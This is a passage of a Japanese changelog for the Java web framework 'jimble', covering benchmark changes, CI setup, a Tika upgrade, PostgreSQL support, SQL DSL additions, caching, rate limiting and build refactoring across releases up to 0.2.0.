| **ベンチマークの内訳が全部説明できるようになった**（NF-P-05 / D-131） | 1リクエスト 約 8,100 byte のうち<b>約 3,700 byte（45%）に名前がありませんでした</b>（部品を1つずつ別に測って並べていたので、合計と一致しない分が残っていました）。<b>段ごとに積んで隣との差を名前にする</b>形に変えたので、名前の無い残りは出ません：足場 504／Context の生成 1,168／ルーティング 455／ハンドラの枠 304／後始末 5,724。**あわせて、アクセスログの実測が 1,000 byte ほど安く出ていたのを直しました**（単体で `Log.access` を呼んで測っていたため、実行 ID・SQL 集計・ホスト情報が載っていませんでした）。<b>正しくは約 3,400 byte ＝ 1リクエストの4割</b>です。**`bench` がまれに理由なく赤くなるのも直しました**：ルート数の比較が byte のぴったり一致で、<b>552 が一度 556 になっただけで落ちて</b>いました（64 byte のすき間を入れています） |
| **ベンチマークを入れた**（NF-P-06 / D-125） | `./gradlew bench` で走ります。CI では毎回流れます。**落とすのは「1回あたりに割り当てた byte 数」だけで、時間では落としません。**共用ランナーの時間は走るたびに 20〜30% ぶれるので、要件にあった「ベースライン比 -10%」をそのまま実装すると**直していないのに赤くなる日**ができるためです（赤が信用されなくなるほうが害が大きい）。割り当て量は同じコードなら機械が変わっても同じ値になります。いまの実測は **1リクエスト 7,969 byte**（うちアクセスログが 2,264 byte）、**ルーティング1回 544 byte / 約 170ns**。時間も `build/bench/bench.txt` に記録します（CI の成果物として持ち帰るだけで、見て落とすことはしません） |
| **マッチ結果はキャッシュしないと決めた**（D-6） | 積み残していた宿題です。測ったところ、**ルートが 1000 本あっても 10 本と 1 byte も変わりません**でした（木を降りているので、ルート数に依らない）。1リクエスト全体の 7% で、DB を触るアプリでは誤差に沈みます。いっぽうキャッシュを持つと**鍵は利用者が送ってくる生のパス**になり、無限に増える表を抱えることになります。得るものが誤差で失うものがヒープなので、入れません |
| **マイグレーション SQL を製品ごとに分けられる**（F-G-20 / D-113） | ファイル名の接尾辞（`001_create_post.mysql.sql` / `001_create_post.postgresql.sql`）。**接尾辞の無いファイルはどちらでも流れる**ので、両製品で通る SQL は分けなくてよい。接尾辞は `db.<名前>.product` に書ける名前と同じ表で見る（`mariadb` は `mysql`）。飛ばしたファイルは起動ログに出る。`examples/blog` の DDL を両製品で書き、**`pgTest` に載せた**（D-112 の残り） |
| **ドキュメントサイトの反映を自動化した**（NF-D-01 / D-117） | **タグを打つと** GitHub Actions がサイトを作り、配る先（`jimble-document`）の `dist/` を置き換えて push します。Cloudflare はそこを見ているので、そのままデプロイされます。**push のたびには反映しません**（サイトだけが公開版より先に進むのを止めるため）。ドキュメントだけ直したときは Actions の画面から手で流せます。あわせて**サイトの原稿をリポジトリに入れました**（`.gitignore`）。それまで原稿が入っていなかったので、CI の「ドキュメントサイトの生成」は**0 ページのサイトを作って成功していました**（`site` タスクは 0 ページでも成功します）。ページ数の確認を CI と反映の両方に入れてあります |
| **CI を入れた**（D-108） | GitHub Actions。`build`（DB なし）／`db`（MariaDB + Redis）／`pg`（PostgreSQL + Redis）の3ジョブ。`dbTest` / `pgTest` / `codegenCheck`（F-G-14）/ `migrate → codegen → compileJava` の連鎖（NF-T-07）/ サンプルアプリの疎通（NF-T-06）/ ドキュメントサイトの生成（NF-D-03）が毎回回る。**標準ランナーだけ**で、larger runner は使わない |
| **待ち受けを始めてから止め方を預けていた**（D-110） | `JimbleServer` は `WebServer` を start したあとに `Shutdown.add(...)` していたので、**そのあいだに `jimbleRun` が止めに来ると何も止まらなかった**（古いアプリがポートを握ったまま残る）。start の前に預けるようにした。あわせて `stop()` は待ち受け前なら即座に抜ける（猶予のぶん黙って寝ないように） |
| **`pgTest` が PostgreSQL のつもりで MySQL に繋ぎに行っていた**（D-112） | `application.pgtest.conf` が無いモジュール（`examples/blog`）では `application.conf` に落ちるため。**手元は MySQL も立っているので通ってしまい**、CI の PostgreSQL だけのジョブで初めて落ちた。conf が無いモジュールは `pgTest` を飛ばす（`SKIPPED` としてログに出る） |
| **Gradle 9 でプラグインの検証が落ちていた**（D-111） | キャッシュの可否と入力の正規化の注釈が無かった。Gradle 8 は警告で流すが 9 はエラー。`enableStricterValidation` を入れて**手元でも 9 と同じ厳しさ**で見るようにし、あわせて javadoc の警告 14 件も潰した |
| **サンプルアプリが、まっさらな DB では動かなかった**（D-109） | `examples/blog` は MQ のテーブルをバッチの入口でしか作っていないのに、**キューに積むのは Web** だった。まっさらな DB で記事を登録すると「トランザクションのコミットに失敗しました」で 500。**いちどでもバッチを動かしたマシンでは動く**ので手元では気づけず、**CI を入れた初回に出た**。起動時に用意するものを `Bootstrap` 1か所にまとめ、3つの入口とテストがそれを呼ぶようにした。落とし穴のページにも足した |
| **Apache Tika を 3.3.2 → 4.0.0 に上げた**（D-115） | `Parser.parse` / `Detector.detect` が `TikaInputStream` を取るようになり、`Detector.detect` に `ParseContext` が増え、`Metadata` が `HttpHeaders` / `TIFF` を実装しなくなった（`Metadata.CONTENT_TYPE` → `HttpHeaders.CONTENT_TYPE`、`Metadata.IMAGE_WIDTH` → `TIFF.IMAGE_WIDTH`）。**種別判定の答えは1つも変わっていません**（同じテストを両方の版で流して確認。そのために `FileUtil` に初めてテストを付けました）。**依存が増えます**：`juniversalchardet`（MPL-1.1）が消え、`tika-encoding-detector-mojibuster` / `tika-ml-core` / `tika-parser-datauri-commons` と **commonmark**（tika-core 4 の既定出力が Markdown になったため）が入ります。実行時クラスパスで約 +0.5MB |
| **画像の幅と高さが取れるようになった**（D-116） | いままで**常に 0** でした（`AutoDetectParser` に画像を読む parser が無いため）。JDK の `ImageIO` でヘッダだけを読みます（PNG / JPEG / GIF / BMP / TIFF）。**WebP は `ImageIO` に無いのでコンテナを自前で読みます**（`VP8 ` / `VP8L` / `VP8X`）。画素は展開しないので大きな画像でもヒープを食いません。**HEIC / AVIF / SVG と動画は 0 のまま**です。`tika-parser-image-module` は +9 jar / 約 5.4MB（pdfbox 一式）になるので入れていません |
| **CSV の文字コードと区切り文字が取れるようになった**（D-116） | 種別を名前から決め直すときに**文字コードごと差し替えていました**。あわせて、`text/csv; charset=UTF-8` のようなパラメータ付きの種別が CSV として扱われなかったのと、拡張子の無い一時ファイル（アップロードの置き場所）が CSV として扱われなかったのも直しました |
| **依存の脆弱性を見る口を作った**（NF-S-07） | Gradle の依存グラフを GitHub に登録して Dependabot alerts に当てる。あわせて Dependabot で週1の更新 PR |
| **`UrlUtil.normalizeUrl`**（D-107） | **未エンコードの URL でも、エンコード済みの URL でも、同じ答えになる**（2回通しても変わらない）。ホストは punycode にする。移送してきた `fullUrlEncode` は<b>エンコード済みを二重にし、ホストをパーセントエンコードしていた</b>（DNS が引けない）。`urlToEncodeUrl` は<b>パスの空白を `+` にしていた</b>（`+` が空白なのはフォームの書式だけ）。どちらも呼ばれていないので消さず、javadoc から新しいほうへ案内している |
| **静的配信のルートを外から触れる**（D-70） | `AssetController` / `SpaController` / `MpaController` に `routes()`。`install` した子のルートに `AttributeKey`（認証の除外・流量制限）を付けられる |
| **`NOT IN` の条件を読めるようにした**（D-105） | `NotIn` に `operator()` / `conditionValue()`。`In` と対称になった。**`IN` とは別の演算子（`WhereTerm.NOT_IN`）**にしてある（`NOT IN (1,3)` は「それ以外の全部」なので、1 と 3 の行タグだけ消すと**古い値が返り続ける**）。SQL 結果キャッシュは従来どおりテーブルごと消す安全側のまま |
| **`codegen` が外したテーブルの名前を出す**（D-68） | `session` のように、jimble の管理テーブルとアプリの業務テーブルで名前がぶつかりうる。黙って外すと**自分のテーブルのクラスが生成されないことに気づけない** |

### 中の整理

| | |
|---|---|
| **負荷試験を置いた**（NF-P-08 / D-129） | `./jimble-load/load.sh` で、秒あたりの本数とレイテンシ（p50 / p90 / p99）を測れます。**素の helidon と並べて出す**ので、差がそのまま jimble の上乗せ分です。**依存は1つも増えていません**（Java で書いてあるので Mac でも Linux でも同じものが走ります）。`jimble-load` は<b>公開しません</b>。**CI では回しません**（D-125。共用ランナーの時間は 20〜30% ぶれるため） |
| **負荷試験を置いた**（NF-P-08 / D-129） | `./jimble-load/load.sh` で、秒あたりの本数とレイテンシ（p50 / p90 / p99）を測れます。**素の helidon と、アクセスログを切った jimble と並べて出す**ので、<b>helidon との差が jimble の上乗せ分、切った版との差がアクセスログ1行の代金</b>です（D-130）。**依存は1つも増えていません**（Java で書いてあるので Mac でも Linux でも同じものが走ります）。`jimble-load` は<b>公開しません</b>。**CI では回しません**（D-125。共用ランナーの時間は 20〜30% ぶれるため） |
| **ビルドの規約を `build-logic` へ移した**（D-13。**完了**） | root の `build.gradle.kts` が 709 行になり、うち 293 行が全モジュール共通の設定でした。`jimble.java-conventions` / `jimble.test-conventions` / `jimble.publish-conventions` の3つに分け、各モジュールの `plugins {}` に書くようにしています。**どのモジュールが何を使っているかが、そのモジュールを見れば分かります。**あわせて **junit の3行が 12 か所から消え**、`examples` には `-sources.jar` / `-javadoc.jar` が作られなくなりました（publish しないので要りません）。root は 369 行、`gradle-plugin` は 199 → 117 行になりました。**フレームワークのコードは1行も変えていません**（`build/central` に出るファイル 330 個と POM 13 個が移行前と 1 byte も変わらないことを確認しています） |
| **POM の必須項目を1か所にした**（NF-L-04 / D-13） | `licenses` / `developers` / `scm` の 25 行を本体と `gradle-plugin` に書き写していて、「直すときは両方直すこと」と注意書きを付けていました。`build-logic` を**別ビルド**（buildSrc ではなく）にしたので、別ビルドである `gradle-plugin` からも取り込めます。あわせて**版の既定値**も `gradle/libs.versions.toml` の `jimble` 1か所に寄せました（以前は3か所に同じ文字列がありました）。**developer から `organization` / `organizationUrl` を外しました**：Maven Central が求めているのは「連絡が付くこと」で所属ではありません（Central にある caffeine / jspecify / fastcsv も `id` / `name` / `email` だけです）。**すでに公開した 0.2.0 の POM は変わりません**（公開済みのものは書き換えられないので、次の版から） |
| **規約プラグインは Kotlin ではなく Java で書いた**（D-13 / D-22） | `plugins { kotlin-dsl }` の実体（`org.gradle.kotlin:gradle-kotlin-dsl-plugins`）は **Gradle の配布物に入っておらず、Plugin Portal からしか取れません**（Maven Central には `org.gradle.kotlin` というグループ自体がありません）。D-22 が「Plugin Portal への依存を持ち込まない」と決めていて、しかもその理由として D-13 を名指ししているので、`java-gradle-plugin`（Gradle 同梱）で書いています。`gradle-plugin` と同じ形なので、読み方も同じです |
| **移送してきたコードの警告を全部潰し、`-Werror` にした**（D-15。**完了**） | `jimble-util` は移送時点の警告を種別ごと（`unchecked` / `rawtypes` / `fallthrough` / `deprecation` / `dangling-doc-comments` / `this-escape` / `cast` / `overloads`）落としていて、**javadoc の doclint も切っていた**。**コンパイル警告 81 件と doclint 45 件を潰して、抑止をやめた。**以降は警告が出たらビルドが落ちる。消せないものは、消せない理由を書いた `@SuppressWarnings` をその場所に付けてある |
| **ヘルスチェックの要件を実態に合わせた**（NF-O-03 / D-106） | 要件は「標準で提供する」と書いてあったが、実装は無く、ドキュメントは「アプリが書いてください」だった。**グレースフルシャットダウンで「先にヘルスチェックだけ落とす」順番をアプリが決めるため**という理由を要件側に書いた |
| **jimble が作るテーブルの名前を1か所に**（D-68） | `io.jimble.db.FrameworkTables`。作る側も codegen の除外側も同じ定数を使う。`GeneratorConf.FRAMEWORK_TABLES` は廃止 |
| **「送信済みなら打ち切る」判定をエラー経路にも通した**（F-C-13） | `Dispatcher` から `isSent()` の直書きが無くなり、判定は `Stage` だけになった |
| 使われていない `Generator.isGenerationRequired` を削除 | スキーマが変わっても版は変わらないので、生成を飛ばす判定には使えない。鮮度は `codegenCheck` が生成物そのものを突き合わせて見る |
| 同名の `FileCharDetecter` が 2 パッケージにあったのを解消 | `io.jimble.util.io.FileCharDetecter` を残し、`io.jimble.util.charset.FileCharDetecter` を削除（後者はどこからも使われていなかった） |

---

## 0.2.0（2026-09-08）

**PostgreSQL に対応した版。**アプリのコードは1行も変えずに
`db.xxx.product = postgresql` だけで動く。

### 追加

| | |
|---|---|
| **PostgreSQL 対応**（F-D-30） | SQL ビルダーとフレームワークの内部テーブルが `db.xxx.product`（`mysql` / `mariadb` / `postgresql`）で切り替わる。**SQL ビルダーを使うアプリ側のコードは変更なし。**識別子の囲み・関数名・upsert・`INSERT IGNORE`・`INTERVAL`・JSON の取り出し・真偽値と JSON のバインド・採番値の取り出しを方言に寄せた。その製品に書けないものは<b>SQL を組み立てたところで `DialectException`</b> になる |
| **テーブル定義クラスの生成が PostgreSQL でも動く**（D-98） | `./gradlew codegen` が `pg_catalog` を読む。連番・既定値・コメント・一意キーを MySQL と同じ形に揃える |
| **SQL DSL の充実**（F-D-31） | 文字列（`lower` / `substring` / `replace` / `lpad` / `locate` …）、数値（`abs` / `mod` / `power` / `greatest` …）、日付（`year` … `weekOfYear` / `dateAdd` / `dateDiff` / `unixTimestamp` …）、条件と型変換（`coalesce` / `nullif` / `ifThenElse` / `cast` / `regexp`）、集約（`countDistinct` / `stddev` / `groupConcat`）、**ウィンドウ関数**（`rowNumber` / `rank` / `lag` / `over` ＋ `PARTITION BY` / `ORDER BY` / `ROWS BETWEEN`）。約 60 個。**両製品で同じ答えを返す** |
| **SQL 結果のキャッシュ**（F-D-28） | `selectCached` / `selectListCached` で結果をキャッシュし、**更新系 SQL が走ったら関係するキャッシュだけを消す**。判定に主キーと一意キーを使う。置き場は `sql_cache.store`（memory / redis / db）。**既定は無効**（`sql_cache.enabled = false`。切っているときは更新側の処理が1行も走らない） |
| **同じ `AsyncData` を面ごとに違う形で返す**（F-A-11） | `TableNest.ON` / `OFF` / `AS_IS`。管理画面はテーブルネスト、ショップはフラット、を<b>同じクラスのまま</b>出し分けられる。既定は `AS_IS` で既存の出力は変わらない |
| **実装済みの API を MCP からも出す**（F-W-27 / F-MCP-15） | `RouteTool` でルートをそのまま MCP のツールにする。`before` / `after` / エラーハンドラ / 流量制限が<b>同じように効く</b> |
| **レートリミット**（F-R-15） | ルートに宣言し、ディスパッチャが `before` より前に見る。トークンバケット。置き場は `rate_limit.store`（memory / redis / db） |
| **グレースフルシャットダウン**（F-X-05） | SIGTERM で「ヘルスチェックだけ落とす → 待つ → 新規を断つ → 処理中を待つ → 止める」 |

### 変更

- `db.xxx.product` が設定に増えた。**書かなければ `mysql`**（既存の設定はそのまま動く）
- `jimble-db` が PostgreSQL の JDBC ドライバを `runtimeOnly` で持つようになった。
  要らなければ `exclude(group = "org.postgresql", module = "postgresql")` で外せる
- `SelectBuilder` / `InsertBuilder` などの `sql()` に `sql(Dialect)` が増えた。
  引数なしの `sql()` は<b>主データソースの製品</b>に落ちる（既存の呼び出しはそのまま）
- `application.local.conf` の `include "application.conf"` が効くようになった

### 直したもの

- **テーブル定義クラスの型の取り違え。**MySQL の `SHOW FULL COLUMNS` は enum / set の
  <b>値そのもの</b>を型名に含めるため、`enum('serial','parallel')` が `int`、
  `enum('unreal','real')` が `double` になっていた。enum / set は `String` に倒す。
  **enum 列を持つアプリは、`codegen` をかけたあとの差分を一度見ること**
- 数の列に関数の既定値（`nextval(...)`、`NaN`）が付いていると、
  生成される Java が<b>コンパイルできない</b>ことがあった
- `selectListWithRowCount` が `ORDER` も `LIMIT` も無い SQL で例外になっていた
- データソースを開くときの例外を「データベースが無い」に潰していたため、
  <b>パスワード違いでもデータベースを作りにいっていた</b>

### 気をつけること

- **テーブル定義クラスの生成（`codegen`）は再実行を推奨。**上の型の取り違えの修正が入る
- PostgreSQL で使うときの制限（空間関数の座標の順、`greatest` / `least` の NULL、
  正規表現の方言など）は [DB を使う](https://jimble.io/ja/db) と
  [SQL DSL](https://jimble.io/ja/sql) にまとめてある

---

## 0.1.0（2026-09-07）

最初の公開。

- Web（Router / Request / Response / SSE / WebSocket / セッション / アセット / SPA / MPA）
- DB（SQL ビルダー / トランザクション / マイグレーション / コード生成 / キャッシュ / 分散ロック）
- バッチ / MQ / バッチ管理画面
- MCP サーバー
- `jimble new` / `migrate` / `codegen` / `jimbleRun`（Gradle プラグイン）
- `AsyncData` の先読み

**アノテーションと DI を使わない。**コードを上から辿れば処理が分かることを最優先にする。
